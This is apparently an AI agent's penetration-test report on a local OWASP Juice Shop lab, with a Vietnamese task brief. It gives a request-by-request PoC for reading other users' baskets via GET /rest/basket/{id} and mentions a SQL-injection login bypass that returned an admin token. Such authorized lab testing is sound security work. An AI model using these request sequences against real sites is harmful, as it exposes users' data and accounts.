# Task #4 — Report

- **Objective:** Giải được nhiều hacking challenge chưa hoàn thành nhất có thể trên
OWASP Juice Shop tại <TARGET_URL>, trong ngân sách thực thi được cấp.
Chỉ tính thành công khi trạng thái solved được ứng dụng xác nhận.
- **Description:** Đây là Juice Shop lab do tôi sở hữu và cho phép kiểm thử.

PHẠM VI
- Target duy nhất: http://127.0.0.1:3000/#/ và các đường dẫn trên cùng origin.
- Được tạo tài khoản, đăng nhập, thay đổi dữ liệu lab và thực hiện
  các kỹ thuật cần thiết để hoàn thành challenge thông qua HTTP
  hoặc trình duyệt nếu có công cụ.
- Không truy cập dịch vụ khác trên host hoặc các container khác.

ĐIỀU KIỆN BLACK-BOX
- Không dùng docker exec/cp, Docker socket, filesystem/volume hay
  kết nối database trực tiếp để đọc source hoặc giải challenge.
- Không clone repository Juice Shop, tải walkthrough/đáp án,
  đọc tutorial.js hoặc endpoint code snippets để lấy lời giải.
- Được phân tích HTML, JavaScript, source map và tài nguyên mà
  target cung cấp qua HTTP trong quá trình kiểm thử.
- Không sửa trực tiếp trạng thái solved, giả mạo Score Board,
  khôi phục tiến độ có sẵn hoặc reset/restart target.

CHIẾN LƯỢC
1. Ghi nhận danh sách challenge và trạng thái ban đầu.
2. Lập kế hoạch theo từng challenge; ưu tiên bài dễ, bài mở khóa
   challenge khác và các hướng có xác suất thành công cao.
3. Chia việc giữa Workers, tránh cùng thử một challenge trùng lặp.
   Phối hợp các thao tác làm thay đổi tài khoản hoặc trạng thái chung.
4. Nếu một hướng bế tắc, ghi lại điều đã thử và chuyển sang hướng
   khác; quay lại khi có thêm dữ kiện.
5. Sau mỗi kết quả, kiểm tra lại trạng thái challenge phía server.
   Có vulnerability hoặc HTTP 200 chưa đồng nghĩa challenge đã solved.
6. Tiếp tục tận dụng thời gian còn lại để giải challenge mới.

BẰNG CHỨNG VÀ KẾT QUẢ
- Mỗi challenge thành công cần có tên/ID, cách tái hiện,
  request/response hoặc bằng chứng trình duyệt, cùng xác nhận solved.
- Cuối lượt, tổng hợp số challenge đã giải và danh sách kèm bằng chứng
  được ứng dụng xác nhận solved.
- Liệt kê challenge chưa giải được cùng lý do hoặc công cụ còn thiếu.
- **Status:** timeout
- **Planner rounds:** 7
- **Coverage:** 10/13 in-scope assets (76.9%)
- **Findings:** 1 · **Facts:** 5 · **Assets:** 13

## Objectives

- [x] Giải được số lượng lớn nhất các challenge OWASP Juice Shop tại http://127.0.0.1:3000 đang ở trạng thái chưa hoàn thành, mỗi challenge chỉ được tính khi ứng dụng tự xác nhận trạng thái solved qua API/Score Board của chính target.
- [ ] Tạo bộ bằng chứng cho từng challenge đã giải: tên/ID challenge, các bước tái hiện, request/response HTTP hoặc bằng chứng trình duyệt, kèm kết quả xác nhận solved từ phía server.
- [ ] Tổng hợp báo cáo cuối lượt: tổng số challenge đã giải được ứng dụng xác nhận, danh sách kèm bằng chứng, và danh sách challenge chưa giải được cùng lý do hoặc công cụ còn thiếu.

## Findings

### #40 — Broken object-level authorization on GET /rest/basket/{id}: any user can read other users' baskets (View Basket)

- **Severity:** medium
- **State:** confirmed
- **From intent:** Exercise business-logic and injection flaws in the shop itself at http://127.0.0.1:3000 by manipulating basket operations (POST/PUT /api/BasketItems with negative or altered quantity/price, adding then updating same-product baskets) and submitting abusive product feedback/reviews via /api/Feedbacks and /api/Products/*/reviews, then confirming via the Score Board API which logic challenges became solved.

**PoC:**

```
1) Register own account: POST /api/Users/ {"email":"logic33@juice.test","password":"Passw0rd!33","passwordRepeat":"Passw0rd!33"} -> 201, id=25.
2) Login: POST /rest/user/login {"email":"logic33@juice.test","password":"Passw0rd!33"} -> token with bid=6 (own basket 6).
3) With that customer token, request foreign baskets:
   GET /rest/basket/1 -> 200 {"id":1,"UserId":1,...} (admin's basket, products Apple/Orange/Eggfruit juice)
   GET /rest/basket/2 -> 200 {"id":2,"UserId":2,...}
   GET /rest/basket/3 -> 200 {"id":3,"UserId":3,...}
No ownership validation is performed on the :id path parameter, so contents of arbitrary baskets (and the owning UserId) leak to any authenticated user. This is the "View Basket" (basketAccessChallenge #87) condition.
Write attempt to another user's basket: POST /api/BasketItems/ {"ProductId":1,"BasketId":3,"quantity":1} with the same token -> 401 {"'error' : 'Invalid BasketId'} (no BasketItem created/updated for basket 3 in this run).
```


## Facts

- **#50** (observed) Enumerated the XSS challenge category on http://127.0.0.1:3000 and confirmed only 2 of the 9 XSS challenges are executable in this deployment (DOM XSS id 20 and Bonus Payload id 101, both solved:false, disabledEnv:null), while all payload-injection attempts could not be executed because the target stopped accepting connections mid-run.
- **#46** (observed) The exposure sweep on http://127.0.0.1:3000 confirmed /robots.txt, the exposed /ftp/ directory listing, /metrics and /.well-known/security.txt are all publicly readable, and the app itself already reports the corresponding exposure challenges as solved (Confidential Document, Forgotten/Sales backups, Misplaced Signature File, Security Policy, Exposed Metrics) — only Privacy Policy (63) and Privacy Policy Proof (64) remain unsolved in this category.
- **#41** (observed) A logged-in low-privilege customer (logic33@juice.test, uid 25, basket 6) could read any other user's basket via GET /rest/basket/{id} (baskets 1, 2, 3 returning UserId 1/2/3), while adding a product into another user's basket via POST /api/BasketItems/ with a foreign BasketId was rejected with 401 "Invalid BasketId"; negative-quantity and feedback/review manipulation avenues were not reached before budget expiry.
- **#36** (observed) SQL injection in the email field of POST /rest/user/login bypassed authentication and returned a valid admin JWT, which the app confirmed as solving the "Login Admin" challenge (solved:true, timestamp matching the request).
- **#35** (observed) GET /api/Challenges/ on the target exposes the full 116-challenge Juice Shop catalog with a server-side solved flag; queried anonymously (whoami returned {"user":{}}) it showed 3 solved at 14:25:36Z and 9 solved (107 unsolved) at 14:26:23Z, of which 18 are disabledEnv="Docker" and 6 are blocked by missing dependency config, leaving ~101 realistically solvable challenges.

## Assets

### service (1)
- `http://127.0.0.1:3000|` · parent: 127.0.0.1

### endpoint (12)
- `http://127.0.0.1:3000/ftp/|get` · parent: http://127.0.0.1:3000|
- `http://127.0.0.1:3000/robots.txt|get` · parent: http://127.0.0.1:3000|
- `http://127.0.0.1:3000/metrics|get` · parent: http://127.0.0.1:3000|
- `http://127.0.0.1:3000/api-docs/swagger.json|get` · parent: http://127.0.0.1:3000|
- `http://127.0.0.1:3000/.well-known/security.txt|get` · parent: http://127.0.0.1:3000|
- `http://127.0.0.1:3000/rest/admin/application-configuration|get` · parent: http://127.0.0.1:3000|
- `http://127.0.0.1:3000/rest/user/whoami|get` · parent: http://127.0.0.1:3000|
- `http://127.0.0.1:3000/api/Challenges/|get` · parent: http://127.0.0.1:3000|
- `http://127.0.0.1:3000/rest/user/login|post` · parent: http://127.0.0.1:3000|
- `http://127.0.0.1:3000/rest/basket/{id}|get` · parent: http://127.0.0.1:3000|
- `http://127.0.0.1:3000/ftp/acquisitions.md|get` · parent: http://127.0.0.1:3000|
- `http://127.0.0.1:3000/ftp/quarantine/|get` · parent: http://127.0.0.1:3000|

